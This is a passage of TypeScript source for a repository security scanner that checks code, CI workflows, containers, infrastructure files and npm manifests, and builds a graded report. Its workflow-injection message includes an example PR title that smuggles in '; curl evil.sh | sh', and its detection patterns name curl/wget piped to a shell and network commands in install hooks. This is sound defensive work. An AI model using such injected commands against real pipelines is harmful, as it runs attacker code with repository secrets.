import { maskC, maskPy } from '../parse'
import type { FileEntry, StackItem } from '../types'
import { isGenerated } from './generated'
import { assignedFrom } from './rule-sets/jsx'
import { CODE_RULES, type CodeRule } from './rules'
import { SECRET_RULES, scanSecrets } from './secrets'
import { applySuppressions, parseIgnoreFile, pathIgnored } from './suppress'
import { OWASP, SEVERITIES, SEVERITY_META, gradeOf, type Finding, type SecurityReport, type Severity } from './types'

export interface AuditInput {
  files: FileEntry[]
  /** every file Strata downloaded: source, manifests, CI config, Dockerfiles, env files */
  texts: Map<string, string>
  /** every path in the repo, including lockfiles and other files Strata does not map */
  allPaths: string[]
  stack: StackItem[]
}

const SIDE = /(^|\/)(tests?|__tests__|spec|specs|e2e|fixtures?|__fixtures__|__mocks__|mocks?|testdata|test-data|examples?|samples?|demos?|docs?|benchmarks?|playground|stories)\/|[._-](test|spec|stories)\.[a-z]+$|(^|\/)test_[^/]+\.py$|_test\.(go|py|rb)$/i
export const isTestLike = (path: string) => SIDE.test(path)

const MAX_PER_RULE_FILE = 5
const MAX_PER_RULE = 40
/** distinct rule ids emitted by the CI, container, IaC, env, package.json and repo-level checks in this file */
const INFRA_CHECKS = 36

const DOWNGRADE: Record<Severity, Severity> = { critical: 'medium', high: 'low', medium: 'low', low: 'info', info: 'info' }

function lineStartIdx(text: string, idx: number) { return text.lastIndexOf('\n', idx - 1) + 1 }
function lineOf(text: string, idx: number) {
  let n = 1
  for (let i = 0; i < idx; i++) if (text.charCodeAt(i) === 10) n++
  return n
}
function lineTextAt(text: string, idx: number) {
  const s = lineStartIdx(text, idx)
  const e = text.indexOf('\n', idx)
  return text.slice(s, e === -1 ? undefined : e)
}
const clip = (s: string, n = 180) => { const t = s.trim(); return t.length > n ? t.slice(0, n) + '…' : t }

function maskFor(ext: string, text: string): string | null {
  if (ext === 'py' || ext === 'rb') return maskPy(text)
  if (['ts', 'tsx', 'js', 'jsx', 'mjs', 'cjs', 'mts', 'cts', 'vue', 'svelte', 'astro', 'go', 'java', 'kt', 'scala', 'cs', 'php', 'c', 'cc', 'cpp', 'h', 'hpp', 'rs', 'swift', 'dart'].includes(ext)) return maskC(text)
  return null
}

const COMMENT_START = /^\s*(\/\/|#(?![{![])|\*|\/\*|<!--|--\s)/

/** Run the SAST rules over one file. Exported for unit tests. */
export function scanCode(path: string, ext: string, text: string, rules: CodeRule[] = CODE_RULES): Finding[] {
  const out: Finding[] = []
  const applicable = rules.filter((r) => r.exts.includes(ext))
  if (!applicable.length) return out
  // minified, vendored and generated files are not the project's own code
  if (text.length > 400_000 || isGenerated(path, text)) return out
  let masked: string | null | undefined
  const test = isTestLike(path)
  for (const rule of applicable) {
    if (rule.requires && !rule.requires.test(text)) continue
    let n = 0
    const re = new RegExp(rule.re.source, rule.re.flags.includes('g') ? rule.re.flags : rule.re.flags + 'g')
    for (const m of text.matchAll(re)) {
      const idx = m.index!
      const line = lineTextAt(text, idx)
      if (masked === undefined) masked = maskFor(ext, text)
      if (rule.inStrings) {
        // allowed inside strings, but not in comments. maskC blanks comments to spaces and string bodies to `_`.
        if (COMMENT_START.test(line)) continue
        if (masked && ext !== 'py' && ext !== 'rb' && masked[idx] === ' ' && !/\s/.test(text[idx])) continue
      } else if (masked && masked[idx] !== text[idx]) {
        continue // match starts inside a comment or string
      }
      let severity = rule.severity
      const r = rule.refine?.({ line, match: m, text, path })
      if (r === false) continue
      if (r) severity = r
      out.push({
        rule: rule.id, title: rule.title, kind: 'code', path, line: lineOf(text, idx), snippet: clip(line),
        severity: test ? DOWNGRADE[severity] : severity, inTest: test || undefined,
        cwe: rule.cwe, owasp: rule.owasp, message: rule.message, fix: rule.fix, confidence: rule.confidence,
      })
      if (++n >= MAX_PER_RULE_FILE) break
    }
  }
  return out
}

/* ---------------- infrastructure & supply-chain checks ---------------- */

type ConfigFinding = Omit<Finding, 'kind' | 'confidence'> & { confidence?: Finding['confidence'] }
const cfg = (f: ConfigFinding, kind: Finding['kind'] = 'config'): Finding => ({ confidence: 'high', ...f, kind })

const UNTRUSTED_CTX = /\$\{\{\s*(github\.event\.(?:issue\.(?:title|body)|pull_request\.(?:title|body|head\.ref|head\.label|head\.repo\.default_branch)|comment\.body|review\.body|review_comment\.body|pages\.[\w.*[\]]*page_name|commits[\w.*[\]]*\.(?:message|author\.(?:email|name))|head_commit\.(?:message|author\.(?:email|name))|discussion\.(?:title|body)|workflow_run\.(?:head_branch|head_commit\.message))|github\.head_ref)\s*\}\}/

export function scanWorkflow(path: string, text: string): Finding[] {
  const out: Finding[] = []
  const lines = text.split('\n')
  const prTarget = /\bpull_request_target\b/.test(text)
  const hasPR = /\bpull_request(_target)?\b/.test(text)
  let runIndent = -1
  let unpinned = 0
  lines.forEach((raw, i) => {
    const ln = i + 1
    const line = raw.replace(/\s+#.*$/, '')
    const indent = raw.search(/\S/)
    if (runIndent >= 0 && raw.trim() && indent <= runIndent) runIndent = -1
    const runStart = line.match(/^(\s*)(?:-\s*)?(run|script)\s*:\s*(.*)$/)
    const inRun = runIndent >= 0 || !!runStart
    if (runStart && /^[|>][-+]?\s*$/.test(runStart[3])) runIndent = runStart[1].length + (raw.trimStart().startsWith('-') ? 2 : 0)

    if (inRun) {
      const m = line.match(UNTRUSTED_CTX)
      if (m) out.push(cfg({
        rule: 'gha-script-injection', title: 'Untrusted input interpolated into a workflow script', severity: 'high', cwe: 78, owasp: 'A03', path, line: ln, snippet: clip(raw),
        message: `\`${m[1]}\` is controlled by whoever opens the issue or PR. GitHub substitutes it into the script before the shell runs, so a title like \`"; curl evil.sh | sh #\` executes with the workflow's token and secrets.`,
        fix: 'Pass the value through an environment variable (env: TITLE: ${{ github.event.issue.title }}) and reference "$TITLE" in the script, quoted.',
      }))
      if (/\becho\b[^\n]*\$\{\{\s*secrets\./.test(line)) out.push(cfg({
        rule: 'gha-secret-echo', title: 'Secret printed in a workflow step', severity: 'medium', cwe: 532, owasp: 'A09', path, line: ln, snippet: clip(raw),
        message: 'GitHub masks exact secret values in logs, but any transformation (base64, substrings, JSON) bypasses masking and leaks the secret into public logs.',
        fix: 'Never echo secrets. Pass them to tools through env vars or stdin.',
      }))
    }
    const uses = line.match(/^\s*(?:-\s*)?uses\s*:\s*["']?([\w.-]+)\/([\w.-]+)(?:\/[^@\s"']*)?@([^\s"'#]+)/)
    if (uses && !['actions', 'github'].includes(uses[1].toLowerCase()) && !/^[0-9a-f]{40}$/.test(uses[3]) && unpinned < 8) {
      unpinned++
      out.push(cfg({
        rule: 'gha-unpinned-action', title: `Third-party action pinned to a mutable tag (${uses[1]}/${uses[2]}@${uses[3]})`, severity: 'low', cwe: 829, owasp: 'A08', path, line: ln, snippet: clip(raw),
        message: 'Tags and branches can be moved. If the action\'s repository is compromised, every workflow using the tag runs the attacker\'s code with your secrets (as happened with tj-actions/changed-files in 2025).',
        fix: 'Pin third-party actions to a full commit SHA and let Dependabot or Renovate update it: uses: owner/action@<40-char-sha> # v1.2.3',
      }, 'supply-chain'))
    }
    if (/^\s*permissions\s*:\s*write-all\b/.test(line)) out.push(cfg({
      rule: 'gha-write-all', title: 'Workflow grants write-all permissions', severity: 'medium', cwe: 250, owasp: 'A01', path, line: ln, snippet: clip(raw),
      message: 'Every step gets a token that can push code, create releases and edit issues. A single compromised step can tamper with the repository.',
      fix: 'Grant only what each job needs, e.g. permissions: { contents: read }.',
    }))
    if (/ACTIONS_ALLOW_UNSECURE_COMMANDS\s*:\s*["']?true/i.test(line)) out.push(cfg({
      rule: 'gha-unsecure-commands', title: 'Deprecated set-env commands re-enabled', severity: 'high', cwe: 94, owasp: 'A08', path, line: ln, snippet: clip(raw),
      message: 'set-env and add-path were disabled because any logged text could inject environment variables into later steps.',
      fix: 'Remove ACTIONS_ALLOW_UNSECURE_COMMANDS and write to $GITHUB_ENV / $GITHUB_PATH instead.',
    }))
    if (hasPR && /^\s*runs-on\s*:\s*\[?\s*["']?self-hosted/.test(line)) out.push(cfg({
      rule: 'gha-self-hosted-pr', title: 'Self-hosted runner used for pull requests', severity: 'medium', cwe: 693, owasp: 'A05', path, line: ln, snippet: clip(raw),
      message: 'Pull requests from forks can run arbitrary code on the self-hosted machine and persist on it between jobs.',
      fix: 'Use GitHub-hosted runners for untrusted PRs, or ephemeral, isolated self-hosted runners.',
    }))
  })
  if (prTarget) {
    const ck = text.match(/ref\s*:\s*\$\{\{\s*(?:github\.event\.pull_request\.head\.(?:sha|ref)|github\.head_ref)\s*\}\}/)
    if (ck) out.push(cfg({
      rule: 'gha-pwn-request', title: 'pull_request_target checks out untrusted PR code', severity: 'critical', cwe: 829, owasp: 'A08', path, line: lineOf(text, ck.index!), snippet: clip(lineTextAt(text, ck.index!)),
      message: 'pull_request_target runs with repository secrets and a write token. Checking out the PR head and then building or testing it runs the fork author\'s code with those privileges ("pwn request").',
      fix: 'Use the pull_request trigger for building untrusted code. If you need secrets, split into a pull_request workflow that uploads artifacts and a workflow_run workflow that consumes them without executing PR code.',
    }))
  }
  if (!/^\s*permissions\s*:/m.test(text)) out.push(cfg({
    rule: 'gha-default-permissions', title: 'Workflow does not restrict GITHUB_TOKEN permissions', severity: 'low', cwe: 250, owasp: 'A01', path, line: 1, snippet: clip(lines[0] ?? ''),
    message: 'Without a permissions block, the token gets the repository default, which is read-write on older repositories and organisations.',
    fix: 'Add a top-level permissions: { contents: read } and widen it per job only where needed.',
  }))
  return out
}

export function scanDockerfile(path: string, text: string): Finding[] {
  const out: Finding[] = []
  const lines = text.split('\n')
  const stages = new Set<string>()
  let lastFrom = -1
  let user: { v: string; ln: number } | null = null
  lines.forEach((raw, i) => {
    const ln = i + 1
    const line = raw.trim()
    const from = line.match(/^FROM\s+(?:--platform=\S+\s+)?(\S+)(?:\s+AS\s+(\S+))?/i)
    if (from) {
      lastFrom = ln; user = null
      const img = from[1]
      if (from[2]) stages.add(from[2].toLowerCase())
      if (img !== 'scratch' && !stages.has(img.toLowerCase()) && !img.includes('$') && (!/[:@]/.test(img.split('/').pop()!) || /:latest$/.test(img))) out.push(cfg({
        rule: 'docker-unpinned-base', title: `Base image without a fixed version (${img})`, severity: 'low', cwe: 1104, owasp: 'A06', path, line: ln, snippet: clip(raw),
        message: 'An untagged or :latest image changes under you, so builds are not reproducible and can silently pick up a broken or compromised release.',
        fix: 'Pin a specific version tag, ideally with a digest: FROM node:22.11-alpine@sha256:…',
      }, 'supply-chain'))
    }
    const u = line.match(/^USER\s+(\S+)/i)
    if (u) user = { v: u[1], ln }
    if (/\b(?:curl|wget)\b[^|]*\|\s*(?:sudo\s+)?(?:ba|z)?sh\b/.test(line)) out.push(cfg({
      rule: 'docker-curl-pipe-sh', title: 'Remote script piped into a shell', severity: 'medium', cwe: 494, owasp: 'A08', path, line: ln, snippet: clip(raw),
      message: 'The script is executed without any integrity check; if the server or the network path is compromised, so is the image.',
      fix: 'Download to a file, verify a checksum or signature, then run it, or use the distribution\'s package manager.',
    }, 'supply-chain'))
    if (/^ADD\s+https?:\/\//i.test(line)) out.push(cfg({
      rule: 'docker-add-url', title: 'ADD with a remote URL', severity: 'low', cwe: 494, owasp: 'A08', path, line: ln, snippet: clip(raw),
      message: 'ADD fetches remote files without verifying them.',
      fix: 'Use ADD --checksum=sha256:… or download and verify with RUN curl + sha256sum.',
    }, 'supply-chain'))
    const sec = line.match(/^(?:ENV|ARG)\s+(\w*(?:PASSWORD|PASSWD|SECRET|TOKEN|API_?KEY|PRIVATE_?KEY|ACCESS_?KEY)\w*)(?:\s*=\s*|\s+)(\S+)/i)
    if (sec && !/^\$|^["']?\$\{/.test(sec[2]) && sec[2].length > 3) out.push(cfg({
      rule: 'docker-secret-env', title: `Secret baked into the image (${sec[1]})`, severity: 'high', cwe: 798, owasp: 'A07', path, line: ln, snippet: clip(raw.replace(sec[2], '•••')),
      message: 'ENV and ARG values are stored in the image layers and visible to anyone who can pull the image (docker history).',
      fix: 'Inject secrets at runtime (environment, mounted secret files) or use BuildKit secrets: RUN --mount=type=secret,id=…',
    }))
  })
  if (lastFrom > 0 && !/^FROM\s+scratch/im.test(lines[lastFrom - 1] ?? '')) {
    const u = user as { v: string; ln: number } | null
    if (!u || /^(root|0)(:|$)/.test(u.v)) out.push(cfg({
      rule: 'docker-root-user', title: 'Container runs as root', severity: 'medium', cwe: 250, owasp: 'A05', path, line: u?.ln ?? lastFrom, snippet: clip(lines[(u?.ln ?? lastFrom) - 1] ?? ''),
      message: 'If the app is compromised, the attacker is root inside the container, which makes container escapes and host damage much easier.',
      fix: 'Create an unprivileged user and switch to it before CMD: RUN adduser -D app && USER app (many base images ship a "node" or "nobody" user).',
    }))
  }
  return out
}

export function scanCompose(path: string, text: string): Finding[] {
  const out: Finding[] = []
  // values that also appear as a user or database name are local-development defaults, not secrets
  const envValues = new Set([...text.matchAll(/^\s*-?\s*["']?\w*(?:USER|DB|DATABASE|NAME)\w*["']?\s*[:=]\s*["']?([^\s"']+)/gim)].map((m) => m[1].toLowerCase()))
  text.split('\n').forEach((raw, i) => {
    const ln = i + 1, line = raw.replace(/\s+#.*$/, '')
    if (/^\s*privileged\s*:\s*true/.test(line)) out.push(cfg({ rule: 'compose-privileged', title: 'Privileged container', severity: 'high', cwe: 250, owasp: 'A05', path, line: ln, snippet: clip(raw), message: 'privileged: true gives the container almost all host capabilities and device access — effectively root on the host.', fix: 'Remove privileged and add only the specific capabilities needed with cap_add.' }))
    if (/\/var\/run\/docker\.sock/.test(line)) out.push(cfg({ rule: 'compose-docker-socket', title: 'Docker socket mounted into a container', severity: 'high', cwe: 250, owasp: 'A05', path, line: ln, snippet: clip(raw), message: 'Access to the Docker socket is equivalent to root on the host: the container can start new privileged containers.', fix: 'Avoid mounting the socket; if a tool needs it, use a filtering proxy such as docker-socket-proxy with read-only access.' }))
    if (/^\s*network_mode\s*:\s*["']?host/.test(line)) out.push(cfg({ rule: 'compose-host-network', title: 'Container shares the host network', severity: 'medium', cwe: 668, owasp: 'A05', path, line: ln, snippet: clip(raw), message: 'Host networking removes network isolation, exposing every port the container opens on the host.', fix: 'Use the default bridge network and publish only the ports you need.' }))
    const db = line.match(/["']?(?:0\.0\.0\.0:)?(5432|3306|27017|6379|9200|5984|11211):\1["']?/)
    if (db) out.push(cfg({ rule: 'compose-db-port', title: `Database port ${db[1]} published on all interfaces`, severity: 'low', cwe: 668, owasp: 'A05', path, line: ln, snippet: clip(raw), message: 'Publishing a database port makes it reachable from the network, and many local databases run without passwords.', fix: 'Bind to localhost ("127.0.0.1:5432:5432") or drop the port mapping and connect over the compose network.' }))
    const pw = line.match(/^\s*-?\s*["']?(\w*(?:PASSWORD|SECRET|TOKEN|API_KEY)\w*)["']?\s*[:=]\s*["']?([^\s"'$][^\s"']{3,})/)
    const devDefault = !!pw && (envValues.has(pw[2].toLowerCase()) || /^(changeme|password|example|secret|postgres|root|admin|test)$|(^|[_-])(dev|local|test|example|demo)([_-]|$)/i.test(pw[2]))
    if (pw && !/^\$\{/.test(pw[2]) && !devDefault) out.push(cfg({ rule: 'compose-hardcoded-secret', title: `Hardcoded ${pw[1]} in compose file`, severity: 'low', cwe: 798, owasp: 'A07', path, line: ln, snippet: clip(raw.replace(pw[2], '•••')), message: 'Credentials in compose files are committed with the repo and often reused outside development.', fix: 'Reference an env file that is git-ignored (env_file: .env) or use ${VAR} substitution.' }))
  })
  return out
}

export function scanK8s(path: string, text: string): Finding[] {
  if (!/^\s*kind\s*:/m.test(text) || !/^\s*apiVersion\s*:/m.test(text)) return []
  const out: Finding[] = []
  text.split('\n').forEach((raw, i) => {
    const ln = i + 1, line = raw.replace(/\s+#.*$/, '')
    if (/^\s*privileged\s*:\s*true/.test(line)) out.push(cfg({ rule: 'k8s-privileged', title: 'Privileged pod', severity: 'high', cwe: 250, owasp: 'A05', path, line: ln, snippet: clip(raw), message: 'Privileged containers can access host devices and escape to the node.', fix: 'Set privileged: false and drop all capabilities.' }))
    if (/^\s*allowPrivilegeEscalation\s*:\s*true/.test(line)) out.push(cfg({ rule: 'k8s-priv-escalation', title: 'Privilege escalation allowed', severity: 'medium', cwe: 250, owasp: 'A05', path, line: ln, snippet: clip(raw), message: 'Processes can gain more privileges than their parent (setuid binaries).', fix: 'Set allowPrivilegeEscalation: false.' }))
    if (/^\s*(?:runAsUser\s*:\s*0\b|runAsNonRoot\s*:\s*false)/.test(line)) out.push(cfg({ rule: 'k8s-root', title: 'Pod runs as root', severity: 'medium', cwe: 250, owasp: 'A05', path, line: ln, snippet: clip(raw), message: 'Running as UID 0 increases the impact of any container compromise.', fix: 'Set runAsNonRoot: true and a non-zero runAsUser.' }))
    if (/^\s*host(?:Network|PID|IPC)\s*:\s*true/.test(line)) out.push(cfg({ rule: 'k8s-host-namespace', title: 'Pod shares a host namespace', severity: 'medium', cwe: 668, owasp: 'A05', path, line: ln, snippet: clip(raw), message: 'Sharing the host network, PID or IPC namespace breaks isolation between the pod and the node.', fix: 'Remove hostNetwork/hostPID/hostIPC unless the workload is a node-level agent.' }))
    if (/^\s*-?\s*image\s*:\s*["']?[^\s"']+:latest["']?\s*$/.test(line)) out.push(cfg({ rule: 'k8s-latest-image', title: 'Image uses the :latest tag', severity: 'low', cwe: 1104, owasp: 'A06', path, line: ln, snippet: clip(raw), message: 'Deployments with :latest are not reproducible and make rollbacks unreliable.', fix: 'Pin an explicit version or digest.' }, 'supply-chain'))
  })
  return out
}

export function scanTerraform(path: string, text: string): Finding[] {
  const out: Finding[] = []
  text.split('\n').forEach((raw, i) => {
    const ln = i + 1, line = raw.replace(/\s+(#|\/\/).*$/, '')
    if (/cidr_blocks\s*=\s*\[[^\]]*"0\.0\.0\.0\/0"/.test(line) || /cidr_ipv4\s*=\s*"0\.0\.0\.0\/0"/.test(line)) out.push(cfg({ rule: 'tf-open-ingress', title: 'Security group open to the whole internet', severity: 'medium', cwe: 284, owasp: 'A05', path, line: ln, snippet: clip(raw), message: '0.0.0.0/0 allows traffic from any address. That is right for a public load balancer on 443, but dangerous for SSH, databases or admin ports.', fix: 'Restrict the CIDR to known ranges, or put the service behind a load balancer / VPN.' }))
    if (/\bacl\s*=\s*"public-read(?:-write)?"/.test(line)) out.push(cfg({ rule: 'tf-public-bucket', title: 'Storage bucket is publicly readable', severity: 'high', cwe: 284, owasp: 'A01', path, line: ln, snippet: clip(raw), message: 'Public buckets are one of the most common causes of data leaks.', fix: 'Use private ACLs with S3 Block Public Access, and serve public assets through a CDN.' }))
    if (/\b(?:storage_)?encrypted\s*=\s*false/.test(line)) out.push(cfg({ rule: 'tf-unencrypted', title: 'Encryption at rest disabled', severity: 'medium', cwe: 311, owasp: 'A02', path, line: ln, snippet: clip(raw), message: 'Unencrypted volumes and databases expose data if snapshots or disks leak.', fix: 'Set encrypted = true (and a KMS key where supported).' }))
    if (/\bpublicly_accessible\s*=\s*true/.test(line)) out.push(cfg({ rule: 'tf-public-db', title: 'Database is publicly accessible', severity: 'high', cwe: 284, owasp: 'A05', path, line: ln, snippet: clip(raw), message: 'The database gets a public IP and can be reached (and brute-forced) from the internet.', fix: 'Set publicly_accessible = false and connect through private networking.' }))
  })
  return out
}

const ENV_FILE = /(^|\/)\.env(\.[\w-]+)?$/
const ENV_TEMPLATE = /\.(example|sample|template|dist|defaults|tmpl|tpl|schema)$|\.env\.(test|ci)$/i

export function scanEnvFile(path: string, text: string): Finding[] {
  if (!ENV_FILE.test(path) || ENV_TEMPLATE.test(path)) return []
  const lines = text.split('\n')
  const idx = lines.findIndex((l) => {
    const m = l.match(/^\s*(?:export\s+)?([A-Z0-9_]+)\s*=\s*["']?([^"'#\s]+)/i)
    return m && m[2].length >= 6 && /SECRET|PASSWORD|PASSWD|TOKEN|KEY|PRIVATE|CREDENTIAL|DSN|DATABASE_URL|AUTH/i.test(m[1]) && !/^(changeme|your|xxx|placeholder|<)/i.test(m[2])
  })
  if (idx === -1) return []
  const key = lines[idx].split('=')[0].trim()
  return [cfg({
    rule: 'env-file-committed', title: `Environment file with secrets committed (${path})`, severity: 'high', cwe: 538, owasp: 'A05', path, line: idx + 1, snippet: `${key}=•••`,
    message: '.env files are meant to stay on one machine. Committing one publishes every secret in it to everyone with read access, forever (git history).',
    fix: 'Rotate the secrets, delete the file from the repo and history, add .env to .gitignore, and commit a .env.example with empty values instead.',
  })]
}

export function scanPackageJson(path: string, text: string, workspacePackages: Set<string> = new Set()): Finding[] {
  let pkg: any
  try { pkg = JSON.parse(text) } catch { return [] }
  const out: Finding[] = []
  const lines = text.split('\n')
  const lineOfKey = (k: string) => Math.max(1, lines.findIndex((l) => l.includes(`"${k}"`)) + 1)
  for (const hook of ['preinstall', 'install', 'postinstall', 'prepare']) {
    const s = pkg.scripts?.[hook]
    if (typeof s === 'string' && /\b(curl|wget|node\s+-e|bash\s+-c|sh\s+-c|powershell|eval)\b|https?:\/\//.test(s)) out.push(cfg({
      rule: 'npm-install-script', title: `Network or shell command in the ${hook} script`, severity: 'medium', cwe: 506, owasp: 'A08', path, line: lineOfKey(hook), snippet: clip(`"${hook}": "${s}"`),
      message: 'Install hooks run automatically on every machine that installs the package, including CI. Downloading and executing code there is the classic supply-chain attack pattern.',
      fix: 'Avoid network calls in install hooks; ship what you need in the package, or make the step an explicit opt-in script.',
    }, 'supply-chain'))
  }
  for (const field of ['dependencies', 'devDependencies', 'optionalDependencies']) {
    for (const [name, ver] of Object.entries<string>(pkg[field] ?? {})) {
      if (typeof ver !== 'string') continue
      // "*" for a package that lives in this repo is how npm/yarn/pnpm workspaces link local packages
      if (workspacePackages.has(name) || ver.startsWith('workspace:')) continue
      if (ver === '*' || ver === 'latest' || ver === '') out.push(cfg({
        rule: 'npm-unbounded-version', title: `Dependency ${name} accepts any version ("${ver || 'empty'}")`, severity: 'low', cwe: 1104, owasp: 'A06', path, line: lineOfKey(name), snippet: clip(`"${name}": "${ver}"`),
        message: 'Any future release, including a malicious or breaking one, will be installed automatically.',
        fix: 'Use a caret or exact range and commit a lockfile.',
      }, 'supply-chain'))
      else if (/^(git\+|git:|github:|https?:)/.test(ver) && !/#[0-9a-f]{7,40}$/.test(ver)) out.push(cfg({
        rule: 'npm-git-dependency', title: `Dependency ${name} installed from an unpinned URL`, severity: 'low', cwe: 829, owasp: 'A08', path, line: lineOfKey(name), snippet: clip(`"${name}": "${ver}"`),
        message: 'Git and tarball dependencies bypass the registry\'s immutability: the branch can change at any time.',
        fix: 'Publish to a registry, or pin to a full commit hash (#<sha>).',
      }, 'supply-chain'))
    }
  }
  return out
}

/* ---------------- repo-level checks ---------------- */

function repoChecks(input: AuditInput): Finding[] {
  const out: Finding[] = []
  const paths = new Set(input.allPaths)
  const has = (re: RegExp) => input.allPaths.some((p) => re.test(p))
  const stackNames = new Set(input.stack.map((s) => s.name))
  const pkg = input.texts.get('package.json')
  let deps: Record<string, string> = {}
  if (pkg) { try { const j = JSON.parse(pkg); deps = { ...j.dependencies, ...j.devDependencies } } catch { /* ignore */ } }
  const runtimeDeps = (() => { try { return Object.keys(JSON.parse(pkg ?? '{}').dependencies ?? {}) } catch { return [] } })()

  if (pkg && runtimeDeps.length && !['package-lock.json', 'yarn.lock', 'pnpm-lock.yaml', 'bun.lockb', 'bun.lock', 'npm-shrinkwrap.json'].some((f) => paths.has(f))) {
    out.push(cfg({
      rule: 'no-lockfile', title: 'No lockfile committed for npm dependencies', severity: 'low', cwe: 1104, owasp: 'A06', path: 'package.json', line: 1, snippet: '',
      message: 'Without a lockfile every install resolves fresh versions, so builds are not reproducible and a compromised patch release is picked up automatically.',
      fix: 'Commit package-lock.json (or yarn.lock / pnpm-lock.yaml) and use npm ci in CI.',
    }, 'supply-chain'))
  }
  if ((stackNames.has('Express') || 'express' in deps) && !('helmet' in deps)) {
    out.push(cfg({
      rule: 'express-no-helmet', title: 'Express app without security headers (helmet)', severity: 'low', cwe: 693, owasp: 'A05', path: 'package.json', line: 1, snippet: '',
      message: 'Express sends no security headers by default (no CSP, HSTS, X-Content-Type-Options, frame protection) and advertises itself with X-Powered-By.',
      fix: 'app.use(helmet()) and app.disable("x-powered-by").', confidence: 'medium',
    }))
  }
  if ((stackNames.has('Express') || 'express' in deps) && !Object.keys(deps).some((d) => /rate-limit|ratelimit|rate-limiter|slow-down/.test(d))) {
    out.push(cfg({
      rule: 'express-no-rate-limit', title: 'No rate limiting library found', severity: 'info', cwe: 770, owasp: 'A04', path: 'package.json', line: 1, snippet: '',
      message: 'Login, signup and password-reset endpoints without rate limits are open to credential stuffing and brute force.',
      fix: 'Add express-rate-limit (or a gateway/WAF rule) on authentication and expensive endpoints.', confidence: 'low',
    }))
  }
  if (!has(/(^|\/)SECURITY\.md$/i)) out.push(cfg({
    rule: 'no-security-policy', title: 'No security policy (SECURITY.md)', severity: 'info', owasp: 'A09', path: 'SECURITY.md', line: 1, snippet: '',
    message: 'Researchers who find a vulnerability have no private channel to report it, so reports end up as public issues.',
    fix: 'Add SECURITY.md with supported versions and a private contact, and enable GitHub private vulnerability reporting.',
  }))
  if (input.files.some((f) => /package\.json$|requirements|pyproject|go\.mod|Cargo\.toml|Gemfile|composer\.json/.test(f.path)) && !has(/^\.github\/(dependabot\.ya?ml)$|(^|\/)renovate\.json5?$|^\.renovaterc/)) out.push(cfg({
    rule: 'no-dependency-updates', title: 'No automated dependency updates', severity: 'info', owasp: 'A06', path: '.github/dependabot.yml', line: 1, snippet: '',
    message: 'Without Dependabot or Renovate, security patches in dependencies are only picked up when someone remembers to update.',
    fix: 'Add .github/dependabot.yml for each package ecosystem (and github-actions).',
  }, 'supply-chain'))
  return out
}

/**
 * dangerouslySetInnerHTML fed by `const html = render(...)`: if the module that exports `render` escapes or
 * sanitises its output, the finding becomes a reminder to keep it that way rather than a likely bug.
 */
function softenEscapedHtml(findings: Finding[], texts: Map<string, string>) {
  for (const f of findings) {
    if (f.rule !== 'react-dangerous-html' || f.severity !== 'medium') continue
    const v = f.snippet.match(/__html:\s*([A-Za-z_$][\w$]*)\s*\}/)?.[1]
    const fn = v ? assignedFrom(texts.get(f.path) ?? '', v) : null
    if (!fn) continue
    const exporter = new RegExp(`export\\s+(?:async\\s+)?(?:function\\s+|const\\s+)${fn}\\b`)
    for (const [p, t] of texts) {
      if (!exporter.test(t)) continue
      if (/escapeHtml|escape\(|sanitize|DOMPurify|xss\(|&lt;/.test(t)) {
        f.severity = 'info'
        f.message = `The HTML comes from ${fn}() in ${p}, which escapes its output, so this is lower risk. ${f.message}`
      }
      break
    }
  }
}

/* ---------------- main ---------------- */

export function scanSecurity(input: AuditInput): SecurityReport {
  const findings: Finding[] = []
  const byPath = new Map(input.files.map((f) => [f.path, f]))
  const ignore = parseIgnoreFile(input.texts.get('.strataignore'))
  const workspacePackages = new Set<string>()
  for (const [p, t] of input.texts) {
    if (!/(^|\/)package\.json$/.test(p)) continue
    try { const n = JSON.parse(t).name; if (n) workspacePackages.add(n) } catch { /* not JSON */ }
  }
  let filesScanned = 0
  for (const [path, text] of input.texts) {
    if (pathIgnored(path, ignore)) continue
    filesScanned++
    const f = byPath.get(path)
    const ext = f?.ext ?? (path.includes('.') ? path.split('.').pop()!.toLowerCase() : '')
    const name = path.split('/').pop()!
    const test = isTestLike(path) || f?.layer === 'tests' || f?.layer === 'docs'
    if (!/\.(lock|sum)$|lock\.json$|-lock\.ya?ml$|\.min\.(js|css)$|\.map$|\.svg$/.test(name)) findings.push(...scanSecrets(path, text, test))
    findings.push(...scanCode(path, ext, text))
    if (/^\.github\/workflows\/[^/]+\.ya?ml$/.test(path)) findings.push(...scanWorkflow(path, text))
    if (/(^|\/)(Dockerfile|Containerfile)([.-][\w.-]+)?$|\.dockerfile$/i.test(path)) findings.push(...scanDockerfile(path, text))
    if (/(^|\/)(docker-)?compose[\w.-]*\.ya?ml$/i.test(path)) findings.push(...scanCompose(path, text))
    else if (/\.ya?ml$/.test(path) && !path.startsWith('.github/')) findings.push(...scanK8s(path, text))
    if (/\.tf$/.test(path)) findings.push(...scanTerraform(path, text))
    findings.push(...scanEnvFile(path, text))
    if (/(^|\/)package\.json$/.test(path) && !/node_modules/.test(path)) findings.push(...scanPackageJson(path, text, workspacePackages))
  }
  findings.push(...repoChecks(input))
  softenEscapedHtml(findings, input.texts)
  const { kept, suppressed } = applySuppressions(findings, input.texts, ignore)

  // cap noisy rules so one pattern cannot drown everything else
  const perRule = new Map<string, number>()
  const capped = kept
    .sort((a, b) => SEVERITIES.indexOf(a.severity) - SEVERITIES.indexOf(b.severity) || a.path.localeCompare(b.path) || a.line - b.line)
    .filter((f) => { const n = (perRule.get(f.rule) ?? 0) + 1; perRule.set(f.rule, n); return n <= MAX_PER_RULE })

  return { ...summarize(capped, filesScanned), suppressed }
}

export function summarize(input: Finding[], filesScanned: number): SecurityReport {
  const findings = [...input].sort((a, b) => SEVERITIES.indexOf(a.severity) - SEVERITIES.indexOf(b.severity) || a.path.localeCompare(b.path) || a.line - b.line)
  const counts = Object.fromEntries(SEVERITIES.map((s) => [s, 0])) as Record<Severity, number>
  for (const f of findings) counts[f.severity]++
  const score = securityScore(findings)
  const owasp = new Map<string, number>()
  for (const f of findings) if (f.owasp && f.severity !== 'info') owasp.set(f.owasp, (owasp.get(f.owasp) ?? 0) + 1)
  return {
    findings, counts, score, grade: gradeOf(score), filesScanned,
    // code rules + provider secret formats + the generic credential check + infrastructure/supply-chain/repo checks
    rulesRun: CODE_RULES.length + SECRET_RULES.length + 1 + INFRA_CHECKS,
    byOwasp: [...owasp.entries()].map(([key, count]) => ({ key, label: OWASP[key] ?? key, count })).sort((a, b) => b.count - a.count),
  }
}

const CONF: Record<Finding['confidence'], number> = { high: 1, medium: 0.8, low: 0.5 }

/**
 * 100 minus a penalty per (rule, severity) group. Repeats of the same rule add logarithmically, so
